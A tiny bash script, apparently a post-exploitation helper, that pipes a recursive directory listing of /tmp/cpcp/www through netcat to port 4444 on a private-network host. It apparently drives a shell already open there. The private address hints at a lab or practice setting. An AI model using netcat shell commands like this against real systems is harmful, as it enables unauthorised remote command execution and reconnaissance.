#!/bin/bash
HOST="192.168.1.101"

echo "[+] Checking www directory..."
cat << 'EOF' | nc $HOST 4444 -w 5
ls -laR /tmp/cpcp/www/
EOF
